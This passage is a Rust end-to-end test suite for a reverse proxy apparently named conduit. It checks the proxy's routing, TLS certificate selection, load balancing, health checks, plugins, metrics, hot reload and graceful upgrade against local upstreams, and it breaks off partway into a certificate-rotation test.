//! Runs the real binary against local upstreams and checks behavior over the wire.

#[path = "support/h2_upstream.rs"]
mod h2_upstream;

use std::collections::{BTreeSet, HashMap};
use std::io::{BufRead, BufReader, Read, Write};
use std::net::{TcpListener, TcpStream};
use std::path::{Path, PathBuf};
use std::process::{Child, Command, Stdio};
use std::sync::atomic::{AtomicBool, AtomicU8, AtomicUsize, Ordering};
use std::sync::{Arc, Mutex};
use std::thread;
use std::time::{Duration, Instant};

use openssl::asn1::Asn1Time;
use openssl::bn::{BigNum, MsbOption};
use openssl::ec::{EcGroup, EcKey};
use openssl::hash::MessageDigest;
use openssl::nid::Nid;
use openssl::pkey::{PKey, Private};
use openssl::ssl::{SslConnector, SslMethod, SslSession, SslStream, SslVerifyMode, SslVersion};
use openssl::x509::extension::{
    BasicConstraints, ExtendedKeyUsage, KeyUsage, SubjectAlternativeName,
};
use openssl::x509::{X509, X509Builder, X509NameBuilder};

/// A conduit a test starts ends with the test process, even when that is killed (an
/// interrupted run, a cancelled CI job) and no `Drop` runs. One left behind keeps its ports,
/// and a later run that picks the same port range talks to it: the "flaky" failures where a
/// test's own conduit was running but not listening, its port answered by an orphan.
trait DieWithTests {
    fn die_with_tests(&mut self) -> &mut Self;
}

impl DieWithTests for Command {
    fn die_with_tests(&mut self) -> &mut Self {
        // SAFETY: prctl is async-signal-safe and touches no memory of the parent.
        unsafe {
            std::os::unix::process::CommandExt::pre_exec(self, || {
                if libc::prctl(libc::PR_SET_PDEATHSIG, libc::SIGKILL) != 0 {
                    return Err(std::io::Error::last_os_error());
                }
                Ok(())
            })
        }
    }
}

/// A port for conduit to listen on. Not from `bind(0)`: that port is released before conduit
/// binds it, sits in the kernel's ephemeral range (32768 and up) where the client sockets of
/// all tests running in parallel take their source ports, and `bind(0)` in another test can
/// return it again. Under the release build's connection rate another test's server ended
/// up on a port meant for this one. Ports here are below that range and handed out once per
/// process; the process ID spreads concurrent test runs apart.
fn free_port() -> u16 {
    static NEXT: std::sync::atomic::AtomicU16 = std::sync::atomic::AtomicU16::new(0);
    let base = 10_000 + (std::process::id() % 20) as u16 * 1_000;
    loop {
        let port = base + NEXT.fetch_add(1, Ordering::Relaxed) % 1_000;
        if TcpListener::bind(("127.0.0.1", port)).is_ok() {
            return port;
        }
    }
}

fn self_signed(dir: &Path, name: &str, names: &[&str]) -> (PathBuf, PathBuf) {
    let group = EcGroup::from_curve_name(Nid::X9_62_PRIME256V1).unwrap();
    let key = PKey::from_ec_key(EcKey::generate(&group).unwrap()).unwrap();
    let mut subject = X509NameBuilder::new().unwrap();
    subject
        .append_entry_by_nid(Nid::COMMONNAME, names[0])
        .unwrap();
    let subject = subject.build();
    let mut b = X509Builder::new().unwrap();
    b.set_version(2).unwrap();
    let mut serial = BigNum::new().unwrap();
    serial.rand(64, MsbOption::MAYBE_ZERO, false).unwrap();
    b.set_serial_number(&serial.to_asn1_integer().unwrap())
        .unwrap();
    b.set_subject_name(&subject).unwrap();
    b.set_issuer_name(&subject).unwrap();
    b.set_pubkey(&key).unwrap();
    b.set_not_before(&Asn1Time::days_from_now(0).unwrap())
        .unwrap();
    b.set_not_after(&Asn1Time::days_from_now(30).unwrap())
        .unwrap();
    let mut san = SubjectAlternativeName::new();
    for n in names {
        san.dns(n);
    }
    let ext = san.build(&b.x509v3_context(None, None)).unwrap();
    b.append_extension(ext).unwrap();
    b.sign(&key, MessageDigest::sha256()).unwrap();
    let (c, k) = (
        dir.join(format!("{name}.crt")),
        dir.join(format!("{name}.key")),
    );
    std::fs::write(&c, b.build().to_pem().unwrap()).unwrap();
    std::fs::write(&k, key.private_key_to_pem_pkcs8().unwrap()).unwrap();
    (c, k)
}

/// HTTP/1.1 keep-alive upstream that answers with the request head it received, and names
/// itself in `X-Backend`.
fn echo_upstream() -> (u16, Arc<AtomicUsize>) {
    let listener = TcpListener::bind("127.0.0.1:0").unwrap();
    let port = listener.local_addr().unwrap().port();
    let accepted = Arc::new(AtomicUsize::new(0));
    let counter = accepted.clone();
    thread::spawn(move || {
        for stream in listener.incoming().flatten() {
            counter.fetch_add(1, Ordering::SeqCst);
            thread::spawn(move || serve_echo(stream, port));
        }
    });
    (port, accepted)
}

fn serve_echo(mut stream: TcpStream, port: u16) {
    let mut reader = BufReader::new(stream.try_clone().unwrap());
    loop {
        let mut head = String::new();
        loop {
            let mut line = String::new();
            if reader.read_line(&mut line).unwrap_or(0) == 0 {
                return;
            }
            if line == "\r\n" {
                break;
            }
            head.push_str(&line);
        }
        let len = head
            .lines()
            .find_map(|l| {
                l.to_ascii_lowercase()
                    .strip_prefix("content-length:")
                    .map(|v| v.trim().parse().unwrap_or(0))
            })
            .unwrap_or(0usize);
        let chunked = head
            .to_ascii_lowercase()
            .contains("transfer-encoding: chunked");
        let mut body = vec![0; len];
        if reader.read_exact(&mut body).is_err() {
            return;
        }
        if chunked {
            // Decoded, so a chunked request is echoed like one with a length.
            loop {
                let mut size = String::new();
                if reader.read_line(&mut size).unwrap_or(0) == 0 {
                    return;
                }
                let n = usize::from_str_radix(size.trim().split(';').next().unwrap_or(""), 16)
                    .unwrap_or(0);
                if n == 0 {
                    let mut end = String::new();
                    let _ = reader.read_line(&mut end);
                    break;
                }
                let mut chunk = vec![0; n + 2];
                if reader.read_exact(&mut chunk).is_err() {
                    return;
                }
                body.extend_from_slice(&chunk[..n]);
            }
        }
        // The head lowercased, then the body as received.
        let mut echo = head.to_ascii_lowercase();
        echo.push_str(&String::from_utf8_lossy(&body));
        let resp = format!(
            "HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\nServer: echo-upstream\r\nX-Backend: {port}\r\nContent-Length: {}\r\n\r\n{echo}",
            echo.len()
        );
        if stream.write_all(resp.as_bytes()).is_err() {
            return;
        }
    }
}

#[derive(Debug)]
struct Resp {
    status: u16,
    headers: Vec<(String, String)>,
    body: String,
}

impl Resp {
    fn header(&self, name: &str) -> Option<&str> {
        self.headers
            .iter()
            .find(|(k, _)| k.eq_ignore_ascii_case(name))
            .map(|(_, v)| v.as_str())
    }
}

fn parse(raw: &[u8]) -> Resp {
    let text = String::from_utf8_lossy(raw);
    let (head, body) = text.split_once("\r\n\r\n").unwrap_or((&text, ""));
    let mut lines = head.lines();
    let status = lines
        .next()
        .and_then(|l| l.split_whitespace().nth(1))
        .and_then(|s| s.parse().ok())
        .unwrap_or(0);
    let headers = lines
        .filter_map(|l| l.split_once(':'))
        .map(|(k, v)| (k.trim().to_string(), v.trim().to_string()))
        .collect();
    Resp {
        status,
        headers,
        body: body.to_string(),
    }
}

fn request(path: &str, host: &str, extra: &[(&str, &str)]) -> String {
    let mut r = format!("GET {path} HTTP/1.1\r\nHost: {host}\r\nConnection: close\r\n");
    for (k, v) in extra {
        r.push_str(&format!("{k}: {v}\r\n"));
    }
    r.push_str("\r\n");
    r
}

fn read_all(s: &mut impl Read) -> Vec<u8> {
    let mut out = Vec::new();
    let mut buf = [0u8; 8192];
    loop {
        match s.read(&mut buf) {
            Ok(0) | Err(_) => return out,
            Ok(n) => out.extend_from_slice(&buf[..n]),
        }
    }
}

fn http(port: u16, host: &str, path: &str, extra: &[(&str, &str)]) -> Resp {
    let mut s = TcpStream::connect(("127.0.0.1", port)).unwrap();
    s.set_read_timeout(Some(Duration::from_secs(10))).unwrap();
    s.write_all(request(path, host, extra).as_bytes()).unwrap();
    parse(&read_all(&mut s))
}

/// A completed TLS handshake and the DNS names of the certificate the server presented.
fn tls_connect(port: u16, sni: &str) -> Result<(SslStream<TcpStream>, Vec<String>), String> {
    let mut b = SslConnector::builder(SslMethod::tls()).unwrap();
    b.set_verify(SslVerifyMode::NONE);
    let connector = b.build();
    let tcp = TcpStream::connect(("127.0.0.1", port)).unwrap();
    tcp.set_read_timeout(Some(Duration::from_secs(10))).unwrap();
    let s = connector
        .configure()
        .unwrap()
        .verify_hostname(false)
        .connect(sni, tcp)
        .map_err(|e| e.to_string())?;
    let names = s
        .ssl()
        .peer_certificate()
        .and_then(|c| c.subject_alt_names())
        .map(|sans| {
            sans.iter()
                .filter_map(|n| n.dnsname().map(String::from))
                .collect()
        })
        .unwrap_or_default();
    Ok((s, names))
}

/// Returns the response and the DNS names of the certificate the server presented.
fn https(port: u16, sni: &str, path: &str) -> Result<(Resp, Vec<String>), String> {
    let (mut s, names) = tls_connect(port, sni)?;
    s.write_all(request(path, sni, &[]).as_bytes()).unwrap();
    Ok((parse(&read_all(&mut s)), names))
}

/// The value of the first sample of `name` whose labels include all of `labels`.
fn metric(text: &str, name: &str, labels: &[&str]) -> Option<f64> {
    text.lines()
        .filter(|l| l.starts_with(name) && l[name.len()..].starts_with(['{', ' ']))
        .find(|l| labels.iter().all(|want| l.contains(want)))
        .and_then(|l| l.rsplit(' ').next())
        .and_then(|v| v.parse().ok())
}

fn status_json(admin: u16) -> serde_json::Value {
    let r = http(admin, "localhost", "/status", &[]);
    assert_eq!(r.status, 200, "{r:?}");
    serde_json::from_str(&r.body).unwrap()
}

/// `/status` health of one backend of a pool.
fn backend_state(admin: u16, pool: &str, addr: &str) -> serde_json::Value {
    let s = status_json(admin);
    s["upstreams"]
        .as_array()
        .unwrap()
        .iter()
        .find(|p| p["name"] == pool)
        .and_then(|p| {
            p["backends"]
                .as_array()
                .unwrap()
                .iter()
                .find(|b| b["address"] == addr)
                .cloned()
        })
        .unwrap_or_else(|| panic!("no backend {addr} in pool {pool}: {s}"))
}

struct Proxy {
    child: Child,
    dir: PathBuf,
}

impl Drop for Proxy {
    fn drop(&mut self) {
        // On a failure, say whether conduit was still running (a timing flake) or had exited
        // (a crash, or a listener it could not bind), with the tail of its logs: on CI the
        // test directory is gone with the runner.
        if thread::panicking() {
            let state = match self.child.try_wait() {
                Ok(None) => "still running".to_string(),
                Ok(Some(status)) => format!("exited: {status}"),
                Err(e) => format!("unknown: {e}"),
            };
            eprintln!(
                "conduit {} in {}: {state}",
                self.child.id(),
                self.dir.display()
            );
            if let Ok(out) = Command::new("ss").args(["-ltnpH"]).output() {
                let pid = format!("pid={},", self.child.id());
                let mine: Vec<String> = String::from_utf8_lossy(&out.stdout)
                    .lines()
                    .filter(|l| l.contains(&pid))
                    .map(|l| l.split_whitespace().nth(3).unwrap_or("").to_string())
                    .collect();
                eprintln!("listening on: {mine:?}");
                // Who else holds the ports this configuration listens on.
                let cfg =
                    std::fs::read_to_string(self.dir.join("conduit.yaml")).unwrap_or_default();
                for line in String::from_utf8_lossy(&out.stdout).lines() {
                    let local = line.split_whitespace().nth(3).unwrap_or("");
                    let Some(port) = local.rsplit(':').next() else {
                        continue;
                    };
                    if cfg.contains(&format!(":{port}\"")) && !line.contains(&pid) {
                        eprintln!("other listener on a configured port: {line}");
                    }
                }
            }
            for entry in std::fs::read_dir(&self.dir).into_iter().flatten().flatten() {
                let path = entry.path();
                if path.extension().is_some_and(|e| e == "log") {
                    let text = std::fs::read_to_string(&path).unwrap_or_default();
                    let lines: Vec<&str> = text.lines().collect();
                    let tail = lines[lines.len().saturating_sub(20)..].join("\n");
                    eprintln!("--- {} (last 20 lines)\n{tail}", path.display());
                }
            }
        }
        let _ = self.child.kill();
        let _ = self.child.wait();
        if !thread::panicking() {
            let _ = std::fs::remove_dir_all(&self.dir);
        }
    }
}

fn test_dir(name: &str) -> PathBuf {
    let dir = std::env::temp_dir().join(format!("conduit-e2e-{name}-{}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    dir
}

fn spawn(cfg_path: &Path, extra: &[&str], stderr: &str) -> Child {
    let stderr = std::fs::File::create(cfg_path.with_file_name(stderr)).unwrap();
    Command::new(env!("CARGO_BIN_EXE_conduit"))
        .die_with_tests()
        .args(["run", "-c"])
        .arg(cfg_path)
        .args(extra)
        .stdout(Stdio::null())
        .stderr(stderr)
        .spawn()
        .unwrap()
}

fn signal(pid: u32, sig: &str) {
    let ok = Command::new("kill")
        .args([sig, &pid.to_string()])
        .status()
        .unwrap()
        .success();
    assert!(ok, "kill {sig} {pid}");
}

fn wait_for_port(port: u16) {
    let deadline = Instant::now() + Duration::from_secs(15);
    while TcpStream::connect(("127.0.0.1", port)).is_err() {
        assert!(
            Instant::now() < deadline,
            "conduit did not start listening on {port}"
        );
        thread::sleep(Duration::from_millis(50));
    }
}

fn wait_until(what: &str, timeout: Duration, mut ok: impl FnMut() -> bool) {
    let deadline = Instant::now() + timeout;
    while !ok() {
        assert!(Instant::now() < deadline, "timed out waiting for {what}");
        thread::sleep(Duration::from_millis(100));
    }
}

struct Ports {
    http: u16,
    https: u16,
    admin: u16,
    /// Echo upstream used by most sites.
    upstream: u16,
    /// Connections it accepted.
    accepted: Arc<AtomicUsize>,
    /// Second echo upstream, in the `lb` pool.
    upstream2: u16,
    /// Nothing listens here.
    dead: u16,
}

impl Ports {
    fn new() -> Ports {
        let (upstream, accepted) = echo_upstream();
        Ports {
            http: free_port(),
            https: free_port(),
            admin: free_port(),
            upstream,
            accepted,
            upstream2: echo_upstream().0,
            dead: free_port(),
        }
    }
}

fn config(dir: &Path, p: &Ports) -> String {
    let (wc, wk) = self_signed(dir, "wild", &["*.example.test", "example.test"]);
    let (ec, ek) = self_signed(dir, "exact", &["secure.example.test"]);
    format!(
        r#"
server:
  threads: 1
  shutdown_grace: 1s
  pid_file: {dir}/conduit.pid
  upgrade_sock: {dir}/upgrade.sock
listen:
  http: ["127.0.0.1:{http}"]
  https: ["127.0.0.1:{https}"]
admin:
  listen: "127.0.0.1:{admin}"
access_log:
  path: {dir}/logs/access.log
real_ip:
  header: X-Real-IP
  trusted: ["127.0.0.1/32"]
tls:
  watch_interval: 1s
  certs:
    - {{ name: wild, cert: {wc}, key: {wk} }}
    - {{ name: exact, cert: {ec}, key: {ek} }}
upstreams:
  lb:
    backends:
      - http://127.0.0.1:{up}
      - http://127.0.0.1:{up2}
      - http://127.0.0.1:{dead}
    retries: 1
    health_check: {{ path: /health, interval: 300ms, timeout: 300ms, rise: 1, fall: 1 }}
sites:
  - id: "1"
    hosts: [app.example.test]
    upstream: http://127.0.0.1:{up}
  - id: "2"
    hosts: [secure.example.test]
    upstream: http://127.0.0.1:{up}
    force_https: true
  - id: "3"
    hosts: [pb.example.test]
    upstream: http://127.0.0.1:{up}
    plugins:
      - ip_filter: {{ deny: [203.0.113.0/24] }}
      - headers:
          request: {{ set: {{ X-Env: e2e }} }}
          response: {{ set: {{ Access-Control-Allow-Origin: "*" }}, remove: [Server] }}
      - rules:
          - match: {{ path: {{ regex: "(?i)^/_(/|$)" }} }}
            action: {{ deny: 403 }}
  - id: "5"
    hosts: [dead.example.test]
    upstream: http://127.0.0.1:{dead}
    plugins:
      - headers: {{ response: {{ set: {{ Access-Control-Allow-Origin: "*" }} }} }}
  - id: lb
    hosts: [lb.example.test]
    upstream: lb
  - id: retry
    hosts: [retry.example.test]
    upstream:
      backends: [http://127.0.0.1:{up}, http://127.0.0.1:{dead}]
      passive: {{ failures: 2, eject: 60s }}
"#,
        dir = dir.display(),
        http = p.http,
        https = p.https,
        admin = p.admin,
        up = p.upstream,
        up2 = p.upstream2,
        dead = p.dead,
        wc = wc.display(),
        wk = wk.display(),
        ec = ec.display(),
        ek = ek.display(),
    )
}

#[test]
fn end_to_end() {
    let dir = test_dir("main");
    let p = Ports::new();
    let (http_port, https_port, admin) = (p.http, p.https, p.admin);
    let cfg_path = dir.join("conduit.yaml");
    std::fs::write(&cfg_path, config(&dir, &p)).unwrap();
    let proxy = Proxy {
        child: spawn(&cfg_path, &[], "stderr.log"),
        dir: dir.clone(),
    };
    wait_for_port(http_port);
    wait_for_port(https_port);
    wait_for_port(admin);

    // Proxied over HTTP with forwarding headers and a request id.
    let r = http(
        http_port,
        "app.example.test",
        "/hello?x=1",
        &[("User-Agent", "e2e-test")],
    );
    assert_eq!(r.status, 200, "{r:?}");
    assert!(r.body.starts_with("get /hello?x=1 http/1.1"), "{}", r.body);
    assert!(r.body.contains("x-forwarded-for: 127.0.0.1"), "{}", r.body);
    assert!(r.body.contains("x-real-ip: 127.0.0.1"), "{}", r.body);
    assert!(r.body.contains("x-forwarded-proto: http\r\n"), "{}", r.body);
    assert!(
        r.body.contains("x-forwarded-host: app.example.test\r\n"),
        "{}",
        r.body
    );
    assert!(r.body.contains("host: app.example.test\r\n"), "{}", r.body);
    assert!(!r.body.contains("x-forwarded-scheme"), "{}", r.body);
    assert_eq!(r.header("x-served-by"), None);
    // The default `Server` replaces the upstream's.
    assert_eq!(r.header("server"), Some("conduit"));
    let first_id = r.header("x-request-id").unwrap().to_string();
    assert_eq!(first_id.len(), 24, "{first_id}");
    assert!(
        r.body.contains(&format!("x-request-id: {first_id}\r\n")),
        "{}",
        r.body
    );

    // A trusted peer may name the client and the request id; the chain is extended.
    let r = http(
        http_port,
        "app.example.test",
        "/",
        &[
            ("X-Real-IP", "203.0.113.7"),
            ("X-Forwarded-For", "203.0.113.7"),
            ("X-Request-Id", "edge-42"),
        ],
    );
    assert!(r.body.contains("x-real-ip: 203.0.113.7"), "{}", r.body);
    assert!(
        r.body.contains("x-forwarded-for: 203.0.113.7, 203.0.113.7"),
        "{}",
        r.body
    );
    assert_eq!(r.header("x-request-id"), Some("edge-42"));

    // Upstream connections are pooled across client connections.
    let before = p.accepted.load(Ordering::SeqCst);
    for _ in 0..10 {
        assert_eq!(
            http(http_port, "app.example.test", "/pool", &[]).status,
            200
        );
    }
    let opened = p.accepted.load(Ordering::SeqCst) - before;
    assert!(
        opened <= 1,
        "10 requests opened {opened} upstream connections"
    );

    // HTTPS: exact SAN beats the wildcard; the wildcard covers the rest.
    let (r, names) = https(https_port, "secure.example.test", "/s").unwrap();
    assert_eq!(r.status, 200, "{r:?}");
    assert_eq!(names, vec!["secure.example.test"]);
    assert!(r.body.contains("x-forwarded-proto: https"), "{}", r.body);
    let (_, names) = https(https_port, "app.example.test", "/").unwrap();
    assert_eq!(names, vec!["*.example.test", "example.test"]);
    // No certificate and no default: the handshake is refused.
    assert!(https(https_port, "unknown.invalid", "/").is_err());

    // Force HTTPS, with a small HTML body.
    let r = http(http_port, "secure.example.test", "/a?b=c", &[]);
    assert_eq!(r.status, 301);
    assert_eq!(
        r.header("location"),
        Some("https://secure.example.test/a?b=c")
    );
    assert_eq!(r.header("content-type"), Some("text/html"));
    assert!(r.header("x-request-id").is_some());
    assert!(
        r.body.contains("<h1>301 Moved Permanently</h1>"),
        "{}",
        r.body
    );

    // Routing ignores case and port; the upstream gets the Host the client sent.
    let r = http(http_port, "APP.Example.test:8080", "/", &[]);
    assert_eq!(r.status, 200, "{r:?}");
    assert!(
        r.body.contains("host: app.example.test:8080\r\n"),
        "{}",
        r.body
    );

    // HTTP/2 clients send no Host header, only :authority.
    if let Ok(out) = Command::new("curl")
        .args([
            "-sk",
            "--http2",
            "-o",
            "-",
            "-w",
            "\n%{http_version}",
            "--resolve",
        ])
        .arg(format!("app.example.test:{https_port}:127.0.0.1"))
        .arg(format!("https://app.example.test:{https_port}/h2"))
        .output()
    {
        let text = String::from_utf8_lossy(&out.stdout);
        assert!(text.ends_with("\n2"), "not HTTP/2: {text}");
        assert!(text.starts_with("get /h2 http/1.1"), "{text}");
        assert!(
            text.contains(&format!("host: app.example.test:{https_port}\r\n")),
            "{text}"
        );
    }

    // Upstream down: 502 with a body and the site's plugin headers.
    let r = http(http_port, "dead.example.test", "/", &[]);
    assert_eq!(r.status, 502, "{r:?}");
    assert_eq!(r.header("content-type"), Some("text/html"));
    assert_eq!(r.header("access-control-allow-origin"), Some("*"));
    assert!(r.body.contains("502 Bad Gateway"), "{}", r.body);
    assert_eq!(r.header("cache-control"), Some("no-transform"));

    // Plugins: rules match the normalized path, so encodings do not bypass them; headers
    // apply to local and proxied responses; ip_filter sees the real client address.
    for path in ["/_/", "/%5F/", "//_", "/x/../_/admin"] {
        let r = http(http_port, "pb.example.test", path, &[]);
        assert_eq!(r.status, 403, "{path}");
        assert_eq!(r.header("access-control-allow-origin"), Some("*"), "{path}");
    }
    let r = http(http_port, "pb.example.test", "/api/health", &[]);
    assert_eq!(r.status, 200);
    assert_eq!(r.header("access-control-allow-origin"), Some("*"));
    assert_eq!(r.header("server"), None);
    assert!(r.body.contains("x-env: e2e\r\n"), "{}", r.body);
    let r = http(
        http_port,
        "pb.example.test",
        "/api/health",
        &[("X-Real-IP", "203.0.113.50")],
    );
    assert_eq!(r.status, 403, "{r:?}");
    assert_eq!(http(http_port, "nope.example.org", "/", &[]).status, 404);

    // Load balancing: the dead backend is skipped by retrying the request elsewhere at
    // first, then by its failed health check; both live backends take traffic.
    let dead = format!("127.0.0.1:{}", p.dead);
    let mut served: HashMap<String, usize> = HashMap::new();
    for _ in 0..30 {
        let r = http(http_port, "lb.example.test", "/", &[]);
        assert_eq!(r.status, 200, "{r:?}");
        *served
            .entry(r.header("x-backend").unwrap().to_string())
            .or_default() += 1;
    }
    assert_eq!(served.len(), 2, "{served:?}");
    wait_until(
        "health check marks the dead backend",
        Duration::from_secs(5),
        || backend_state(admin, "lb", &dead)["healthy"] == false,
    );
    assert_eq!(
        backend_state(admin, "lb", &format!("127.0.0.1:{}", p.upstream))["healthy"],
        true
    );

    // Without active checks: a connect failure is retried on the other backend, and two in
    // a row eject the dead one.
    for _ in 0..8 {
        let r = http(http_port, "retry.example.test", "/", &[]);
        assert_eq!(r.status, 200, "{r:?}");
    }
    let state = backend_state(admin, "site:retry", &dead);
    assert_eq!(state["healthy"], true);
    assert_eq!(state["ejected"], true);

    // Admin endpoints.
    let r = http(admin, "localhost", "/healthz", &[]);
    assert_eq!((r.status, r.body.as_str()), (200, "ok\n"));
    let m = http(admin, "localhost", "/metrics", &[]).body;
    assert!(
        metric(
            &m,
            "conduit_requests_total",
            &[r#"site="1""#, r#"code="2xx""#]
        )
        .unwrap()
            >= 10.0,
        "{m}"
    );
    assert!(
        metric(
            &m,
            "conduit_requests_total",
            &[r#"site="5""#, r#"code="5xx""#]
        )
        .unwrap()
            >= 1.0
    );
    assert_eq!(
        metric(
            &m,
            "conduit_backend_up",
            &[r#"pool="lb""#, &format!(r#"backend="{dead}""#)]
        ),
        Some(0.0)
    );
    assert_eq!(
        metric(
            &m,
            "conduit_upstream_retries_total",
            &[r#"pool="site:retry""#]
        ),
        Some(2.0)
    );
    assert_eq!(
        metric(
            &m,
            "conduit_backend_failures_total",
            &[r#"pool="site:retry""#, &format!(r#"backend="{dead}""#)]
        ),
        Some(2.0)
    );
    assert!(
        metric(
            &m,
            "conduit_tls_certificate_expiry_timestamp_seconds",
            &[r#"name="wild""#]
        )
        .unwrap()
            > 1.7e9
    );
    assert!(
        metric(
            &m,
            "conduit_request_duration_seconds_count",
            &[r#"site="1""#]
        )
        .unwrap()
            >= 10.0
    );
    assert!(metric(&m, "process_resident_memory_bytes", &[]).unwrap() > 0.0);
    // One process collector, for the running process: prometheus registers its own on first
    // use of the default registry, before daemonizing, which conduit replaces.
    for name in ["process_resident_memory_bytes ", "process_open_fds "] {
        assert_eq!(m.lines().filter(|l| l.starts_with(name)).count(), 1, "{m}");
    }
    assert_eq!(http(admin, "localhost", "/nope", &[]).status, 404);

    // Hot reload: a new site appears after SIGHUP without dropping the listener, and the
    // unchanged pool keeps its health state.
    assert_eq!(http(http_port, "new.example.org", "/", &[]).status, 404);
    let extra = format!(
        "  - id: \"4\"\n    hosts: [new.example.org]\n    upstream: http://127.0.0.1:{}\n",
        p.upstream
    );
    let text = std::fs::read_to_string(&cfg_path).unwrap() + &extra;
    std::fs::write(&cfg_path, text).unwrap();
    let pid = proxy.child.id().to_string();
    signal(proxy.child.id(), "-HUP");
    wait_until(
        "reload picks up the new site",
        Duration::from_secs(10),
        || http(http_port, "new.example.org", "/", &[]).status == 200,
    );
    assert_eq!(backend_state(admin, "lb", &dead)["healthy"], false);
    // A broken config is rejected and the running one keeps serving.
    std::fs::write(&cfg_path, "sites: [ this is not valid").unwrap();
    signal(proxy.child.id(), "-HUP");
    wait_until(
        "the failed reload is reported",
        Duration::from_secs(5),
        || status_json(admin)["config"]["last_reload"]["ok"] == false,
    );
    assert_eq!(http(http_port, "new.example.org", "/", &[]).status, 200);

    // Access log: one JSON object per request with the timing breakdown.
    thread::sleep(Duration::from_millis(1500));
    let log = std::fs::read_to_string(dir.join("logs/access.log")).unwrap();
    let lines: Vec<serde_json::Value> = log
        .lines()
        .map(|l| serde_json::from_str(l).unwrap_or_else(|e| panic!("{e}: {l}")))
        .collect();
    assert!(lines.len() >= 40, "{log}");
    let first = &lines[0];
    assert_eq!(first["site"], "1");
    assert_eq!(first["uri"], "/hello?x=1");
    assert_eq!(first["status"], 200);
    assert_eq!(first["upstream_status"], 200);
    assert_eq!(first["upstream"], format!("127.0.0.1:{}", p.upstream));
    assert_eq!(first["request_id"], first_id.as_str());
    assert_eq!(first["client"], "127.0.0.1");
    assert_eq!(first["user_agent"], "e2e-test");
    assert!(first["duration_ms"].as_f64().unwrap() > 0.0);
    assert!(first["upstream_header_ms"].as_f64().is_some());
    assert!(
        lines
            .iter()
            .any(|l| l["host"] == "nope.example.org" && l["site"].is_null())
    );
    assert!(
        lines
            .iter()
            .any(|l| l["site"] == "retry" && l["retries"] == 1)
    );
    assert!(
        lines
            .iter()
            .any(|l| l["proto"] == "HTTP/2" && l["tls"].is_string())
    );
    assert!(
        lines
            .iter()
            .any(|l| l["status"] == 502 && l["error"].is_string())
    );

    // Report resident memory of the running proxy.
    let status = std::fs::read_to_string(format!("/proc/{pid}/status")).unwrap();
    let rss = status
        .lines()
        .find(|l| l.starts_with("VmRSS"))
        .unwrap_or("VmRSS: ?");
    eprintln!("conduit {rss}");
}

/// The message of a caught panic (a failed `unwrap` in a client helper names the I/O error).
fn panic_text(e: &(dyn std::any::Any + Send)) -> String {
    e.downcast_ref::<String>()
        .cloned()
        .or_else(|| e.downcast_ref::<&str>().map(|s| s.to_string()))
        .unwrap_or_else(|| "panic".to_string())
}

/// Distinct failures with their counts, most frequent first.
fn tally(failed: &[String]) -> Vec<(usize, &str)> {
    let mut counts = std::collections::HashMap::<&str, usize>::new();
    for f in failed {
        *counts.entry(f.as_str()).or_default() += 1;
    }
    let mut v: Vec<_> = counts.into_iter().map(|(f, n)| (n, f)).collect();
    v.sort_unstable_by(|a, b| b.cmp(a));
    v
}

/// SIGQUIT hands the listeners to a process started with `--upgrade`; clients see no errors.
#[test]
fn graceful_upgrade() {
    let dir = test_dir("upgrade");
    let p = Ports::new();
    let http_port = p.http;
    let cfg_path = dir.join("conduit.yaml");
    std::fs::write(&cfg_path, config(&dir, &p)).unwrap();
    let mut old = Proxy {
        child: spawn(&cfg_path, &[], "old.log"),
        dir: dir.clone(),
    };
    wait_for_port(http_port);

    // Clients keep opening fresh connections for the whole handover.
    let stop = Arc::new(std::sync::atomic::AtomicBool::new(false));
    let load = {
        let stop = stop.clone();
        thread::spawn(move || {
            let (mut ok, mut failed) = (0, Vec::new());
            while !stop.load(Ordering::SeqCst) {
                let r = std::panic::catch_unwind(|| http(http_port, "app.example.test", "/", &[]));
                match r {
                    Ok(r) if r.status == 200 => ok += 1,
                    Ok(r) => failed.push(format!("status {}", r.status)),
                    Err(e) => failed.push(panic_text(&*e)),
                }
            }
            (ok, failed)
        })
    };

    let new = spawn(&cfg_path, &["--upgrade"], "new.log");
    let sock = dir.join("upgrade.sock");
    let deadline = Instant::now() + Duration::from_secs(4);
    while !sock.exists() {
        assert!(
            Instant::now() < deadline,
            "new process never opened the upgrade socket"
        );
        thread::sleep(Duration::from_millis(20));
    }
    signal(old.child.id(), "-QUIT");
    let status = wait_exit(&mut old.child, Duration::from_secs(20));
    assert!(status.success(), "old process exited with {status}");
    // The old process is gone: everything below is served by the new one.
    thread::sleep(Duration::from_millis(300));
    stop.store(true, Ordering::SeqCst);
    let (ok, failed) = load.join().unwrap();
    assert!(
        failed.is_empty(),
        "{} failures during upgrade: {:?}",
        failed.len(),
        tally(&failed)
    );
    assert!(ok > 50, "only {ok} requests completed");
    let (r, _) = https(p.https, "app.example.test", "/").unwrap();
    assert_eq!(r.status, 200);
    // The admin listener moved over too.
    assert_eq!(
        status_json(p.admin)["pid"],
        serde_json::json!(new.id()),
        "admin served by the old process"
    );
    eprintln!("upgrade: {ok} requests, 0 failures");

    // Keep the new process alive for cleanup via the Drop of a second guard.
    let _new = Proxy {
        child: new,
        dir: dir.clone(),
    };
    std::mem::forget(old);
}

/// Requests in a loop until `stop`, each on a fresh connection (a new TLS handshake for
/// HTTPS). Returns successes, failures, and the `rotated*` names seen in certificates.
fn load_until(
    stop: Arc<std::sync::atomic::AtomicBool>,
    tls: bool,
    port: u16,
) -> thread::JoinHandle<(usize, Vec<String>, BTreeSet<String>)> {
    thread::spawn(move || {
        let (mut ok, mut failed, mut seen) = (0, Vec::new(), BTreeSet::new());
        while !stop.load(Ordering::SeqCst) {
            let r = std::panic::catch_unwind(|| {
                if tls {
                    https(port, "app.example.test", "/")
                } else {
                    Ok((http(port, "app.example.test", "/", &[]), Vec::new()))
                }
            });
            match r {
                Ok(Ok((r, names))) if r.status == 200 => {
                    ok += 1;
                    seen.extend(names.into_iter().filter(|n| n.starts_with("rotated")));
                }
                Ok(Ok((r, _))) => failed.push(format!("status {}", r.status)),
                Ok(Err(e)) => failed.push(format!("handshake: {e}")),
                Err(_) => failed.push("connection error".to_string()),
            }
        }
        (ok, failed, seen)
    })
}

/// Names in the certificate served for app.example.test right now.
fn presented(port: u16) -> Vec<String> {
    tls_connect(port, "app.example.test").unwrap().1
}

#[test]
fn rotation_and_reload_under_load() {
    let dir = test_dir("rotate");
    let p = Ports::new();
    let (http_port, https_port, admin) = (p.http, p.https, p.admin);
    let cfg_path = dir.join("conduit.yaml");
    let cfg_text = config(&dir, &p);
    std::fs::write(&cfg_path, &cfg_text).unwrap();
